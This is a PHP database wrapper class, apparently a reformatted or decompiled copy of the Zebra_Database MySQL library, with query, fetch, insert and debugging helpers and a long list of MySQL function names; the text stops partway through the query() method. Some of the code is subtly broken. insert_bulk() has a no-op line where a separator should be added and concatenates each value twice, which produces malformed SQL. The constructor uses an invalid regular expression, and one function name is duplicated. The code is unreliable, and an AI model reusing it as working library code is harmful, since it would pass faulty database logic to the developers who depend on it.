<?php 
class Db
{
    public $affected_rows = null;
    public $cache_path = null;
    public $caching_method = null;
    public $debug = null;
    public $debug_show_backtrace = null;
    public $debug_show_explain = null;
    public $debug_show_records = null;
    public $debugger_ip = null;
    public $disable_warnings = null;
    public $found_rows = null;
    public $halt_on_errors = null;
    public $log_path = null;
    public $max_query_time = null;
    public $memcache_compressed = null;
    public $memcache_host = null;
    public $memcache_port = null;
    public $memcache_key_prefix = null;
    public $minimize_console = null;
    public $notification_address = null;
    public $notifier_domain = null;
    public $returned_rows = null;
    public $resource_path = null;
    private $cached_results = null;
    private $connection = null;
    private $credentials = null;
    private $debug_info = null;
    private $language = null;
    private $memcache = null;
    private $options = null;
    private $path = null;
    private $total_execution_time = null;
    private $transaction_status = null;
    private $unbuffered = null;
    private $warnings = null;
    private $mysql_functions = [
        'ABS', 
        'ACOS', 
        'ADDDATE', 
        'ADDTIME', 
        'AES_DECRYPT', 
        'AES_ENCRYPT', 
        'ANY_VALUE', 
        'AREA', 
        'ASBINARY', 
        'ASWKB', 
        'ASCII', 
        'ASIN', 
        'ASTEXT', 
        'ASWKT', 
        'ASYMMETRIC_DECRYPT', 
        'ASYMMETRIC_DERIVE', 
        'ASYMMETRIC_ENCRYPT', 
        'ASYMMETRIC_SIGN', 
        'ASYMMETRIC_VERIFY', 
        'ATAN', 
        'ATAN2', 
        'ATAN', 
        'AVG', 
        'BENCHMARK', 
        'BIN', 
        'BIT_AND', 
        'BIT_COUNT', 
        'BIT_LENGTH', 
        'BIT_OR', 
        'BIT_XOR', 
        'BUFFER', 
        'CAST', 
        'CEIL', 
        'CEILING', 
        'CENTROID', 
        'CHAR', 
        'CHAR_LENGTH', 
        'CHARACTER_LENGTH', 
        'CHARSET', 
        'COALESCE', 
        'COERCIBILITY', 
        'COLLATION', 
        'COMPRESS', 
        'CONCAT', 
        'CONCAT_WS', 
        'CONNECTION_ID', 
        'CONTAINS', 
        'CONV', 
        'CONVERT', 
        'CONVERT_TZ', 
        'CONVEXHULL', 
        'COS', 
        'COT', 
        'COUNT', 
        'CRC32', 
        'CREATE_ASYMMETRIC_PRIV_KEY', 
        'CREATE_ASYMMETRIC_PUB_KEY', 
        'CREATE_DH_PARAMETERS', 
        'CREATE_DIGEST', 
        'CROSSES', 
        'CURDATE', 
        'CURRENT_DATE', 
        'CURRENT_TIME', 
        'CURRENT_TIMESTAMP', 
        'CURRENT_USER', 
        'CURTIME', 
        'DATABASE', 
        'DATE', 
        'DATE_ADD', 
        'DATE_FORMAT', 
        'DATE_SUB', 
        'DATEDIFF', 
        'DAY', 
        'DAYNAME', 
        'DAYOFMONTH', 
        'DAYOFWEEK', 
        'DAYOFYEAR', 
        'DECODE', 
        'DEFAULT', 
        'DEGREES', 
        'DES_DECRYPT', 
        'DES_ENCRYPT', 
        'DIMENSION', 
        'DISJOINT', 
        'DISTANCE', 
        'ELT', 
        'ENCODE', 
        'ENCRYPT', 
        'ENDPOINT', 
        'ENVELOPE', 
        'EQUALS', 
        'EXP', 
        'EXPORT_SET', 
        'EXTERIORRING', 
        'EXTRACT', 
        'EXTRACTVALUE', 
        'FIELD', 
        'FIND_IN_SET', 
        'FLOOR', 
        'FORMAT', 
        'FOUND_ROWS', 
        'FROM_BASE64', 
        'FROM_DAYS', 
        'FROM_UNIXTIME', 
        'GEOMCOLLFROMTEXT', 
        'GEOMETRYCOLLECTIONFROMTEXT', 
        'GEOMCOLLFROMWKB', 
        'GEOMETRYCOLLECTIONFROMWKB', 
        'GEOMETRYCOLLECTION', 
        'GEOMETRYN', 
        'GEOMETRYTYPE', 
        'GEOMFROMTEXT', 
        'GEOMETRYFROMTEXT', 
        'GEOMFROMWKB', 
        'GEOMETRYFROMWKB', 
        'GET_FORMAT', 
        'GET_LOCK', 
        'GLENGTH', 
        'GREATEST', 
        'GROUP_CONCAT', 
        'GTID_SUBSET', 
        'GTID_SUBTRACT', 
        'HEX', 
        'HOUR', 
        'IF', 
        'IFNULL', 
        'IN', 
        'INET_ATON', 
        'INET_NTOA', 
        'INET6_ATON', 
        'INET6_NTOA', 
        'INSERT', 
        'INSTR', 
        'INTERIORRINGN', 
        'INTERSECTS', 
        'INTERVAL', 
        'IS_FREE_LOCK', 
        'IS_IPV4', 
        'IS_IPV4_COMPAT', 
        'IS_IPV4_MAPPED', 
        'IS_IPV6', 
        'IS_USED_LOCK', 
        'ISCLOSED', 
        'ISEMPTY', 
        'ISNULL', 
        'ISSIMPLE', 
        'JSON_APPEND', 
        'JSON_ARRAY', 
        'JSON_ARRAY_APPEND', 
        'JSON_ARRAY_INSERT', 
        'JSON_CONTAINS', 
        'JSON_CONTAINS_PATH', 
        'JSON_DEPTH', 
        'JSON_EXTRACT', 
        'JSON_INSERT', 
        'JSON_KEYS', 
        'JSON_LENGTH', 
        'JSON_MERGE', 
        'JSON_OBJECT', 
        'JSON_QUOTE', 
        'JSON_REMOVE', 
        'JSON_REPLACE', 
        'JSON_SEARCH', 
        'JSON_SET', 
        'JSON_TYPE', 
        'JSON_UNQUOTE', 
        'JSON_VALID', 
        'LAST_DAY', 
        'LAST_INSERT_ID', 
        'LCASE', 
        'LEAST', 
        'LEFT', 
        'LENGTH', 
        'LINEFROMTEXT', 
        'LINESTRINGFROMTEXT', 
        'LINEFROMWKB', 
        'LINESTRINGFROMWKB', 
        'LINESTRING', 
        'LN', 
        'LOAD_FILE', 
        'LOCALTIME', 
        'LOCALTIMESTAMP', 
        'LOCATE', 
        'LOG', 
        'LOG10', 
        'LOG2', 
        'LOWER', 
        'LPAD', 
        'LTRIM', 
        'MAKE_SET', 
        'MAKEDATE', 
        'MAKETIME', 
        'MASTER_POS_WAIT', 
        'MAX', 
        'MBRCONTAINS', 
        'MBRCOVEREDBY', 
        'MBRCOVERS', 
        'MBRDISJOINT', 
        'MBREQUAL', 
        'MBREQUALS', 
        'MBRINTERSECTS', 
        'MBROVERLAPS', 
        'MBRTOUCHES', 
        'MBRWITHIN', 
        'MD5', 
        'MICROSECOND', 
        'MID', 
        'MIN', 
        'MINUTE', 
        'MLINEFROMTEXT', 
        'MULTILINESTRINGFROMTEXT', 
        'MLINEFROMWKB', 
        'MULTILINESTRINGFROMWKB', 
        'MOD', 
        'MONTH', 
        'MONTHNAME', 
        'MPOINTFROMTEXT', 
        'MULTIPOINTFROMTEXT', 
        'MPOINTFROMWKB', 
        'MULTIPOINTFROMWKB', 
        'MPOLYFROMTEXT', 
        'MULTIPOLYGONFROMTEXT', 
        'MPOLYFROMWKB', 
        'MULTIPOLYGONFROMWKB', 
        'MULTILINESTRING', 
        'MULTIPOINT', 
        'MULTIPOLYGON', 
        'NAME_CONST', 
        'NOT IN', 
        'NOW', 
        'NULLIF', 
        'NUMGEOMETRIES', 
        'NUMINTERIORRINGS', 
        'NUMPOINTS', 
        'OCT', 
        'OCTET_LENGTH', 
        'OLD_PASSWORD', 
        'ORD', 
        'OVERLAPS', 
        'PASSWORD', 
        'PERIOD_ADD', 
        'PERIOD_DIFF', 
        'PI', 
        'POINT', 
        'POINTFROMTEXT', 
        'POINTFROMWKB', 
        'POINTN', 
        'POLYFROMTEXT', 
        'POLYGONFROMTEXT', 
        'POLYFROMWKB', 
        'POLYGONFROMWKB', 
        'POLYGON', 
        'POSITION', 
        'POW', 
        'POWER', 
        'PROCEDURE ANALYSE', 
        'QUARTER', 
        'QUOTE', 
        'RADIANS', 
        'RAND', 
        'RANDOM_BYTES', 
        'RELEASE_ALL_LOCKS', 
        'RELEASE_LOCK', 
        'REPEAT', 
        'REPLACE', 
        'REVERSE', 
        'RIGHT', 
        'ROUND', 
        'ROW_COUNT', 
        'RPAD', 
        'RTRIM', 
        'SCHEMA', 
        'SEC_TO_TIME', 
        'SECOND', 
        'SESSION_USER', 
        'SHA1', 
        'SHA', 
        'SHA2', 
        'SIGN', 
        'SIN', 
        'SLEEP', 
        'SOUNDEX', 
        'SPACE', 
        'SQRT', 
        'SRID', 
        'ST_AREA', 
        'ST_ASBINARY', 
        'ST_ASWKB', 
        'ST_ASGEOJSON', 
        'ST_ASTEXT', 
        'ST_ASWKT', 
        'ST_BUFFER', 
        'ST_BUFFER_STRATEGY', 
        'ST_CENTROID', 
        'ST_CONTAINS', 
        'ST_CONVEXHULL', 
        'ST_CROSSES', 
        'ST_DIFFERENCE', 
        'ST_DIMENSION', 
        'ST_DISJOINT', 
        'ST_DISTANCE', 
        'ST_DISTANCE_SPHERE', 
        'ST_ENDPOINT', 
        'ST_ENVELOPE', 
        'ST_EQUALS', 
        'ST_EXTERIORRING', 
        'ST_GEOHASH', 
        'ST_GEOMCOLLFROMTEXT', 
        'ST_GEOMETRYCOLLECTIONFROMTEXT', 
        'ST_GEOMCOLLFROMTXT', 
        'ST_GEOMCOLLFROMWKB', 
        'ST_GEOMETRYCOLLECTIONFROMWKB', 
        'ST_GEOMETRYN', 
        'ST_GEOMETRYTYPE', 
        'ST_GEOMFROMGEOJSON', 
        'ST_GEOMFROMTEXT', 
        'ST_GEOMETRYFROMTEXT', 
        'ST_GEOMFROMWKB', 
        'ST_GEOMETRYFROMWKB', 
        'ST_INTERIORRINGN', 
        'ST_INTERSECTION', 
        'ST_INTERSECTS', 
        'ST_ISCLOSED', 
        'ST_ISEMPTY', 
        'ST_ISSIMPLE', 
        'ST_ISVALID', 
        'ST_LATFROMGEOHASH', 
        'ST_LENGTH', 
        'ST_LINEFROMTEXT', 
        'ST_LINESTRINGFROMTEXT', 
        'ST_LINEFROMWKB', 
        'ST_LINESTRINGFROMWKB', 
        'ST_LONGFROMGEOHASH', 
        'ST_MAKEENVELOPE', 
        'ST_MLINEFROMTEXT', 
        'ST_MULTILINESTRINGFROMTEXT', 
        'ST_MLINEFROMWKB', 
        'ST_MULTILINESTRINGFROMWKB', 
        'ST_MPOINTFROMTEXT', 
        'ST_MULTIPOINTFROMTEXT', 
        'ST_MPOINTFROMWKB', 
        'ST_MULTIPOINTFROMWKB', 
        'ST_MPOLYFROMTEXT', 
        'ST_MULTIPOLYGONFROMTEXT', 
        'ST_MPOLYFROMWKB', 
        'ST_MULTIPOLYGONFROMWKB', 
        'ST_NUMGEOMETRIES', 
        'ST_NUMINTERIORRING', 
        'ST_NUMINTERIORRINGS', 
        'ST_NUMPOINTS', 
        'ST_OVERLAPS', 
        'ST_POINTFROMGEOHASH', 
        'ST_POINTFROMTEXT', 
        'ST_POINTFROMWKB', 
        'ST_POINTN', 
        'ST_POLYFROMTEXT', 
        'ST_POLYGONFROMTEXT', 
        'ST_POLYFROMWKB', 
        'ST_POLYGONFROMWKB', 
        'ST_SIMPLIFY', 
        'ST_SRID', 
        'ST_STARTPOINT', 
        'ST_SYMDIFFERENCE', 
        'ST_TOUCHES', 
        'ST_UNION', 
        'ST_VALIDATE', 
        'ST_WITHIN', 
        'ST_X', 
        'ST_Y', 
        'STARTPOINT', 
        'STD', 
        'STDDEV', 
        'STDDEV_POP', 
        'STDDEV_SAMP', 
        'STR_TO_DATE', 
        'STRCMP', 
        'SUBDATE', 
        'SUBSTR', 
        'SUBSTRING', 
        'SUBSTRING_INDEX', 
        'SUBTIME', 
        'SUM', 
        'SYSDATE', 
        'SYSTEM_USER', 
        'TAN', 
        'TIME', 
        'TIME_FORMAT', 
        'TIME_TO_SEC', 
        'TIMEDIFF', 
        'TIMESTAMP', 
        'TIMESTAMPADD', 
        'TIMESTAMPDIFF', 
        'TO_BASE64', 
        'TO_DAYS', 
        'TO_SECONDS', 
        'TOUCHES', 
        'TRIM', 
        'TRUNCATE', 
        'UCASE', 
        'UNCOMPRESS', 
        'UNCOMPRESSED_LENGTH', 
        'UNHEX', 
        'UNIX_TIMESTAMP', 
        'UPDATEXML', 
        'UPPER', 
        'USER', 
        'UTC_DATE', 
        'UTC_TIME', 
        'UTC_TIMESTAMP', 
        'UUID', 
        'UUID_SHORT', 
        'VALIDATE_PASSWORD_STRENGTH', 
        'VALUES', 
        'VAR_POP', 
        'VAR_SAMP', 
        'VARIANCE', 
        'VERSION', 
        'WAIT_FOR_EXECUTED_GTID_SET', 
        'WAIT_UNTIL_SQL_THREAD_AFTER_GTIDS', 
        'WEEK', 
        'WEEKDAY', 
        'WEEKOFYEAR', 
        'WEIGHT_STRING', 
        'WITHIN', 
        'X', 
        'Y', 
        'YEAR', 
        'YEARWEEK'
    ];
    public function __construct()
    {
        if( !extension_loaded('mysqli') ) 
        {
            trigger_error('Zebra_Database: mysqli extension is not enabled!', 256);
        }
        $this->path = preg_replace('/\\/', '/', dirname(__FILE__));
        $this->cache_path = $this->path . '/cache/';
        $this->debug_show_records = 20;
        $this->debug = $this->debug_show_backtrace = $this->debug_show_explain = $this->halt_on_errors = $this->minimize_console = false;
        $this->language('english');
        $this->max_query_time = 10;
        $this->log_path = $this->notification_address = $this->notifier_domain = $this->memcache_key_prefix = '';
        $this->total_execution_time = $this->transaction_status = 0;
        $this->caching_method = 'disk';
        $this->cached_results = $this->debug_info = $this->debugger_ip = $this->options = [];
        $this->connection = $this->memcache = $this->memcache_host = $this->memcache_port = $this->memcache_compressed = $this->unbuffered = false;
        $this->warnings = [
            'charset' => true, 
            'memcache' => true
        ];
        if( !isset($_SERVER['HTTP_X_REQUESTED_WITH']) || $_SERVER['HTTP_X_REQUESTED_WITH'] != 'XMLHttpRequest' ) 
        {
            register_shutdown_function([
                $this, 
                '_debug'
            ]);
        }
    }
    public function close($reset_options = false)
    {
        $result = @mysqli_close($this->connection);
        $this->connection = false;
        $this->credentials = [];
        if( $reset_options ) 
        {
            $this->options = [];
        }
        return $result;
    }
    public function connect($host, $user, $password, $database = '', $port = '', $socket = '', $connect = false)
    {
        if( !extension_loaded('memcache') || $this->caching_method == 'memcache' ) 
        {
            unset($this->warnings['memcache']);
        }
        $this->credentials = [
            'host' => $host, 
            'user' => $user, 
            'password' => $password, 
            'database' => $database, 
            'port' => ($port == '' ? ini_get('mysqli.default_port') : $port), 
            'socket' => ($socket == '' ? ini_get('mysqli.default_socket') : $socket)
        ];
        if( $connect ) 
        {
            $this->_connected();
        }
    }
    public function dcount($column, $table, $where = '', $replacements = '', $cache = false, $highlight = false)
    {
        $this->query("\n\n            SELECT\n                COUNT(" . $column . ") AS counted\n            FROM\n                " . $this->_escape($table) . (($where != '' ? ' WHERE ' . $where : '')), $replacements, $cache, false, $highlight);
        if( isset($this->last_result) && $this->last_result !== false && $this->returned_rows > 0 ) 
        {
            $row = $this->fetch_assoc();
            return $row['counted'];
        }
        return false;
    }
    public function delete($table, $where = '', $replacements = '', $highlight = false)
    {
        $this->query("\n\n            DELETE FROM\n                " . $this->_escape($table) . (($where != '' ? ' WHERE ' . $where : '')), $replacements, false, false, $highlight);
        return isset($this->last_result) && $this->last_result !== false;
    }
    public function dlookup($column, $table, $where = '', $replacements = '', $cache = false, $highlight = false)
    {
        $this->query("\n\n            SELECT\n                " . $column . "\n            FROM\n                " . $this->_escape($table) . (($where != '' ? ' WHERE ' . $where : '')) . "\n            LIMIT 1\n\n        ", $replacements, $cache, false, $highlight);
        if( isset($this->last_result) && $this->last_result !== false && $this->returned_rows > 0 ) 
        {
            $row = $this->fetch_assoc();
            if( count($row) == 1 ) 
            {
                return array_pop($row);
            }
            return $row;
        }
        return false;
    }
    public function dmax($column, $table, $where = '', $replacements = '', $cache = false, $highlight = false)
    {
        $this->query("\n\n            SELECT\n                MAX(" . $column . ") AS maximum\n            FROM\n                " . $this->_escape($table) . (($where != '' ? ' WHERE ' . $where : '')), $replacements, $cache, false, $highlight);
        if( isset($this->last_result) && $this->last_result !== false && $this->returned_rows > 0 ) 
        {
            $row = $this->fetch_assoc();
            return $row['maximum'];
        }
        return false;
    }
    public function dsum($column, $table, $where = '', $replacements = '', $cache = false, $highlight = false)
    {
        $this->query("\n\n            SELECT\n                SUM(" . $column . ") AS total\n            FROM\n                " . $this->_escape($table) . (($where != '' ? ' WHERE ' . $where : '')), $replacements, $cache, false, $highlight);
        if( isset($this->last_result) && $this->last_result !== false && $this->found_rows > 0 ) 
        {
            $row = $this->fetch_assoc();
            return $row['total'];
        }
        return false;
    }
    public function error()
    {
        return mysqli_error($this->connection);
    }
    public function escape($string)
    {
        if( !$this->_connected() ) 
        {
            return false;
        }
        if( get_magic_quotes_gpc() ) 
        {
            $string = stripslashes($string);
        }
        return mysqli_real_escape_string($this->connection, $string);
    }
    public function fetch_assoc($resource = '')
    {
        if( !$this->_connected() ) 
        {
            return false;
        }
        if( $resource == '' && isset($this->last_result) && $this->last_result !== false ) 
        {
            $resource =& $this->last_result;
        }
        if( $this->_is_result($resource) ) 
        {
            $result = mysqli_fetch_assoc($resource);
            if( $resource->type == 1 ) 
            {
                $this->_manage_unbuffered_query_info($resource, $result);
            }
            return $result;
        }
        else if( is_integer($resource) && isset($this->cached_results[$resource]) ) 
        {
            $result = current($this->cached_results[$resource]);
            next($this->cached_results[$resource]);
            return $result;
        }
        return $this->_log('errors', ['message' => $this->language['not_a_valid_resource']]);
    }
    public function fetch_assoc_all($index = '', $resource = '')
    {
        if( !$this->_connected() ) 
        {
            return false;
        }
        if( $resource == '' && isset($this->last_result) && $this->last_result !== false ) 
        {
            $resource =& $this->last_result;
        }
        if( $this->_is_result($resource) || is_integer($resource) && isset($this->cached_results[$resource]) ) 
        {
            $result = [];
            if( @$this->seek(0, $resource) ) 
            {
                while( $row = $this->fetch_assoc($resource) ) 
                {
                    if( trim($index) != '' && isset($row[$index]) ) 
                    {
                        $result[$row[$index]] = $row;
                        continue;
                    }
                    $result[] = $row;
                }
            }
            return $result;
        }
        return $this->_log('errors', ['message' => $this->language['not_a_valid_resource']]);
    }
    public function fetch_obj($resource = '')
    {
        if( !$this->_connected() ) 
        {
            return false;
        }
        if( $resource == '' && isset($this->last_result) && $this->last_result !== false ) 
        {
            $resource =& $this->last_result;
        }
        if( $this->_is_result($resource) ) 
        {
            $result = mysqli_fetch_object($resource);
            if( $resource->type == 1 ) 
            {
                $this->_manage_unbuffered_query_info($resource, $result);
            }
            return $result;
        }
        else if( is_integer($resource) && isset($this->cached_results[$resource]) ) 
        {
            $result = current($this->cached_results[$resource]);
            next($this->cached_results[$resource]);
            if( $result !== false ) 
            {
                $result = (object)$result;
            }
            return $result;
        }
        return $this->_log('errors', ['message' => $this->language['not_a_valid_resource']]);
    }
    public function fetch_obj_all($index = '', $resource = '')
    {
        if( !$this->_connected() ) 
        {
            return false;
        }
        if( $resource == '' && isset($this->last_result) && $this->last_result !== false ) 
        {
            $resource =& $this->last_result;
        }
        if( $this->_is_result($resource) || is_integer($resource) && isset($this->cached_results[$resource]) ) 
        {
            $result = [];
            if( @$this->seek(0, $resource) ) 
            {
                while( $row = $this->fetch_obj($resource) ) 
                {
                    if( trim($index) != '' && property_exists($row, $index) ) 
                    {
                        $result[$row->$index] = $row;
                        continue;
                    }
                    $result[] = $row;
                }
            }
            return $result;
        }
        return $this->_log('errors', ['message' => $this->language['not_a_valid_resource']]);
    }
    public function free_result($resource = '')
    {
        if( !$this->_connected() ) 
        {
            return false;
        }
        if( $resource == '' && isset($this->last_result) && $this->last_result !== false ) 
        {
            $resource =& $this->last_result;
        }
        if( $this->_is_result($resource) ) 
        {
            @mysqli_free_result($resource);
        }
    }
    public function get_columns($resource = '')
    {
        if( !$this->_connected() ) 
        {
            return false;
        }
        if( $resource == '' && isset($this->last_result) && $this->last_result !== false ) 
        {
            $resource =& $this->last_result;
        }
        if( $this->_is_result($resource) ) 
        {
            $result = [];
            while( $column_info = mysqli_fetch_field($resource) ) 
            {
                $result[$column_info->name] = get_object_vars($column_info);
            }
            return $result;
        }
        else if( is_integer($resource) && isset($this->cached_results[$resource]) ) 
        {
            return $this->column_info;
        }
        return $this->_log('errors', ['message' => $this->language['not_a_valid_resource']]);
    }
    public function get_link()
    {
        if( $this->_connected() ) 
        {
            return $this->connection;
        }
        return false;
    }
    public function get_selected_database()
    {
        if( $this->_connected() ) 
        {
            return $this->credentials['database'];
        }
        return false;
    }
    public function get_table_columns($table)
    {
        $this->query("\n\n            SHOW COLUMNS FROM " . $this->_escape($table) . "\n\n        ");
        return $this->fetch_assoc_all('Field');
    }
    public function get_table_status($table = '')
    {
        if( strpos($table, '.') !== false ) 
        {
            list($database, $table) = explode('.', $table, 2);
        }
        $this->query("\n            SHOW\n            TABLE\n            STATUS\n            " . ((isset($database) ? ' IN ' . $this->_escape($database) : '')) . "\n            " . ((trim($table) != '' ? 'LIKE ?' : '')) . "\n        ", [$table]);
        return $this->fetch_assoc_all('Name');
    }
    public function get_tables($database = '')
    {
        $result = $this->fetch_assoc_all('', $this->query("\n            SHOW TABLES" . (($database != '' ? ' IN ' . $this->_escape($database) : ''))));
        $tables = [];
        foreach( $result as $tableName ) 
        {
            $tables[] = array_pop($tableName);
        }
        return $tables;
    }
    public function implode($pieces)
    {
        $result = '';
        foreach( $pieces as $piece ) 
        {
            $result .= ((($result != '' ? ',' : '')) . '\'' . $this->escape($piece) . '\'');
        }
        return $result;
    }
    public function insert($table, $columns, $ignore = false, $highlight = false)
    {
        $cols = $this->_escape(array_keys($columns));
        $values = '';
        foreach( $columns as $column_name => $value ) 
        {
            $values .= ($values != '' ? ', ' : '');
            if( $this->_is_mysql_function($value) ) 
            {
                $values .= $value;
                unset($columns[$column_name]);
            }
            else
            {
                $values .= '?';
            }
        }
        $this->query("\n\n            INSERT" . (($ignore ? ' IGNORE' : '')) . " INTO\n                " . $this->_escape($table) . "\n                (" . $cols . ")\n            VALUES\n                (" . $values . ')', array_values($columns), false, false, $highlight);
        return isset($this->last_result) && $this->last_result !== false;
    }
    public function insert_bulk($table, $columns, $data, $ignore = false, $highlight = false)
    {
        $values = array_values($data);
        if( !is_array(array_pop($values)) ) 
        {
            return $this->_log('errors', ['message' => $this->language['data_not_an_array']]);
        }
        $sql = "\n            INSERT" . (($ignore ? ' IGNORE' : '')) . " INTO\n                " . $this->_escape($table) . "\n                (" . '`' . implode('`,`', $columns) . '`' . ")\n            VALUES\n        ";
        $sql_values = $value_set = '';
        foreach( $data as $values ) 
        {
            $sql_values .= ((($sql_values != '' ? ', ' : '')) . '(');
            $value_set = '';
            foreach( $values as $value ) 
            {
                ($value_set != '' ? ', ' : '');
                $value_set .= ((($this->_is_mysql_function($value) ? $value : '"' . $this->escape($value) . '"')) . (($this->_is_mysql_function($value) ? $value : '"' . $this->escape($value) . '"')));
            }
            $sql_values .= ($value_set . ')');
        }
        $sql .= $sql_values;
        $this->query($sql, '', false, false, $highlight);
        return isset($this->last_result) && $this->last_result !== false;
    }
    public function insert_id()
    {
        if( !$this->_connected() ) 
        {
            return false;
        }
        if( isset($this->last_result) && $this->last_result !== false ) 
        {
            return mysqli_insert_id($this->connection);
        }
        return $this->_log('errors', ['message' => $this->language['not_a_valid_resource']]);
    }
    public function insert_update($table, $columns, $update = [], $highlight = false)
    {
        if( !is_array($update) ) 
        {
            $update = [];
        }
        $cols = $this->_escape(array_keys($columns));
        $values = '';
        foreach( $columns as $column_name => $value ) 
        {
            $values .= ($values != '' ? ', ' : '');
            if( $this->_is_mysql_function($value) ) 
            {
                $values .= $value;
                unset($columns[$column_name]);
            }
            else
            {
                $values .= '?';
            }
        }
        if( empty($update) ) 
        {
            $update_cols = $this->_build_sql($columns);
            $update = $columns;
        }
        else
        {
            $update_cols = $this->_build_sql($update);
        }
        $this->query("\n\n            INSERT INTO\n                " . $this->_escape($table) . "\n                (" . $cols . ")\n            VALUES\n                (" . $values . ")\n            ON DUPLICATE KEY UPDATE\n                " . $update_cols, array_merge(array_values($columns), array_values($update)), false, false, $highlight);
        return isset($this->last_result) && $this->last_result !== false;
    }
    public function language($language)
    {
        $this->language = [
            'affected_rows' => 'affected rows', 
            'backtrace' => 'backtrace', 
            'cache_path_not_writable' => 'Could not cache query. Make sure path exists and is writable.', 
            'cannot_use_parameter_marker' => 'Cannot use a parameter marker ("?", question mark) in <br><br><pre>%s</pre><br>Use an actual value instead as it will be automatically escaped.', 
            'close_all' => 'close all', 
            'could_not_connect_to_database' => 'Could not connect to database', 
            'could_not_connect_to_memcache_server' => 'Could not connect to the memcache server', 
            'could_not_seek' => 'could not seek to specified row', 
            'could_not_select_database' => 'Could not select database', 
            'could_not_write_to_log' => 'Could not write to log file. Make sure the folder exists and is writable.', 
            'date' => 'Date', 
            'email_subject' => 'Slow query on %s!', 
            'email_content' => "The following query exceeded normal running time of %s seconds by running %s seconds: \n\n %s", 
            'error' => 'Error', 
            'errors' => 'errors', 
            'execution_time' => 'execution time', 
            'explain' => 'explain', 
            'data_not_an_array' => 'The third argument of <em>insert_bulk()</em> needs to be an array of arrays.', 
            'file' => 'File', 
            'file_could_not_be_opened' => 'Could not open file', 
            'from_cache' => 'from cache', 
            'function' => 'Function', 
            'globals' => 'globals', 
            'invalid_option' => '%s is an invalid connection option', 
            'line' => 'Line', 
            'memcache_extension_not_installed' => "Memcache extension not found.<br><span>\n                                                    For using memcache as caching method, PHP version must be 4.3.3+, must be compiled with the\n                                                    <a href=\"http://pecl.php.net/package/memcache\">memcached</a> extension, and needs to be\n                                                    configured with <em>--with-zlib[=DIR]</em>.</span>", 
            'miliseconds' => 'ms', 
            'mysql_error' => 'MySQL error', 
            'no' => 'No', 
            'no_active_session' => 'You have chosen to cache query results in sessions but there are no active session. Call <a href="http://php.net/manual/en/function.session-start.php" target="_blank">session_start()</a> before using the library!', 
            'no_transaction_in_progress' => 'No transaction in progress.', 
            'not_a_valid_resource' => 'Not a valid resource (make sure you specify a resource as argument for fetch_assoc()/fetch_obj() if you are executing a query inside the loop)', 
            'optimization_needed' => '<strong>WARNING</strong>: The first few results returned by this query are the same as returned by <strong>%s</strong> other queries!', 
            'options_before_connect' => 'The "option" method must be called before connecting to a MySQL server', 
            'returned_rows' => 'returned rows', 
            'seconds' => 'seconds', 
            'successful_queries' => 'successful queries', 
            'to_top' => 'to the top', 
            'transaction_in_progress' => 'Transaction could not be started as another transaction is in progress.', 
            'unbuffered' => 'unbuffered', 
            'unbuffered_queries_cannot_be_cached' => 'Unbuffered queries cannot be cached', 
            'unsuccessful_queries' => 'unsuccessful queries', 
            'unusable_method_unbuffered_queries' => '%s() method cannot be used with unbuffered queries', 
            'warning_charset' => 'No default charset and collation were set. Call <a href="http://stefangabos.ro/wp-content/docs/Zebra_Database/Zebra_Database/Zebra_Database.html#methodset_charset">set_charset()</a> after connecting to the database.', 
            'warning_memcache' => 'The "memcache" extension is available on you server - consider using memcache for caching query results.<br>See <a href="http://stefangabos.ro/wp-content/docs/Zebra_Database/Zebra_Database/Zebra_Database.html#var$caching_method">the documentation</a> for more information.', 
            'warning_replacements_not_array' => '<em>$replacements</em> must be an arrays of values', 
            'warning_replacements_wrong_number' => 'the number of items to replace is different than the number of items in the <em>$replacements</em> array', 
            'warning_wait_timeout' => 'The value of MySQL\'s <em>wait_timeout</em> variable is set to %s. The <em>wait_timeout</em> variable represents the time, in seconds, that MySQL will wait before killing an idle connection. After a script finishes execution, the MySQL connection is not actually terminated but it is put in an idle state and is being reused if the same user requires a database connection (a very common scenario is when users navigate through the pages of a website). The default value of <em>wait_timeout</em> is 28800 seconds, or 8 hours. If you have lots of visitors this can lead to a <em><a href="http://dev.mysql.com/doc/refman/5.5/en/too-many-connections.html" target="_blank">Too many connections</a></em> error, as eventualy there will be times when no <a href="http://dev.mysql.com/doc/refman/5.5/en/server-system-variables.html#sysvar_max_connections" target="_blank">free connections</a> will be available. The recommended value is 300 seconds (5 minutes).', 
            'warning' => 'Warning', 
            'warnings' => 'warnings', 
            'yes' => 'Yes'
        ];
    }
    public function optimize($table = '')
    {
        if( strpos($table, '.') !== false ) 
        {
            $database = substr($table, 0, strpos($table, '.'));
        }
        $tables = $this->get_table_status($table);
        foreach( $tables as $table ) 
        {
            $this->query('OPTIMIZE TABLE ' . ((isset($database) ? $this->_escape($database) . '.' : '')) . $this->_escape($table['Name']));
        }
    }
    public function option($option, $value = '')
    {
        if( $this->connection ) 
        {
            return $this->_log('errors', ['message' => $this->language['options_before_connect']]);
        }
        if( is_array($option) ) 
        {
            foreach( $option as $property => $value ) 
            {
                $this->options[$property] = $value;
            }
        }
        else
        {
            $this->options[$option] = $value;
        }
    }
    public function parse_file($path)
    {
        $file_content = file($path);
        if( $file_content ) 
        {
            $query = '';
            foreach( $file_content as $sql_line ) 
            {
                $tsql = trim($sql_line);
                if( $tsql != '' && substr($tsql, 0, 2) != '--' && substr($tsql, 0, 1) != '#' ) 
                {
                    $query .= $sql_line;
                    if( preg_match('/;\s*$/', $sql_line) ) 
                    {
                        $this->query($query);
                        $query = '';
                    }
                }
            }
            return true;
        }
        return $this->_log('errors', ['message' => $this->language['file_could_not_be_opened']]);
    }
    public function query($sql, $replacements = '', $cache = false, $calc_rows = false, $highlight = false)
    {
        if( !$this->_connected() ) 
        {
            return false;
        }
        unset($this->affected_rows);
        if( $replacements != '' && !is_array($replacements) ) 
        {
            return $this->_log('unsuccessful-queries', [
                'query' => $sql, 
                'error' => $this->language['warning_replacements_not_array']
            ]);
        }
        if( $replacements != '' && is_array($replacements) && !empty($replacements) ) 
        {
            preg_match_all('/\?/', $sql, $matches, PREG_OFFSET_CAPTURE);
            if( !empty($matches[0]) && count($matches[0]) != count($replacements) ) 
            {
                return $this->_log('unsuccessful-queries', [
                    'query' => $sql, 
                    'error' => $this->language['warning_replacements_wrong_number']
                ]);
            }
            $pattern1 = $pattern2 = $replacements1 = $replacements2 = [];
            foreach( $matches[0] as $match ) 
            {
                $pattern1[] = '/\\' . $match[0] . '/';
            }
            foreach( $replacements as $key => $replacement ) 
            {
                $randomstr = md5(microtime()) . $key;
                $replacements1[] = $randomstr;
                if( $replacement === null ) 
                {
                    $replacements2[$key] = 'NULL';
                }
                else if( is_array($replacement) ) 
                {
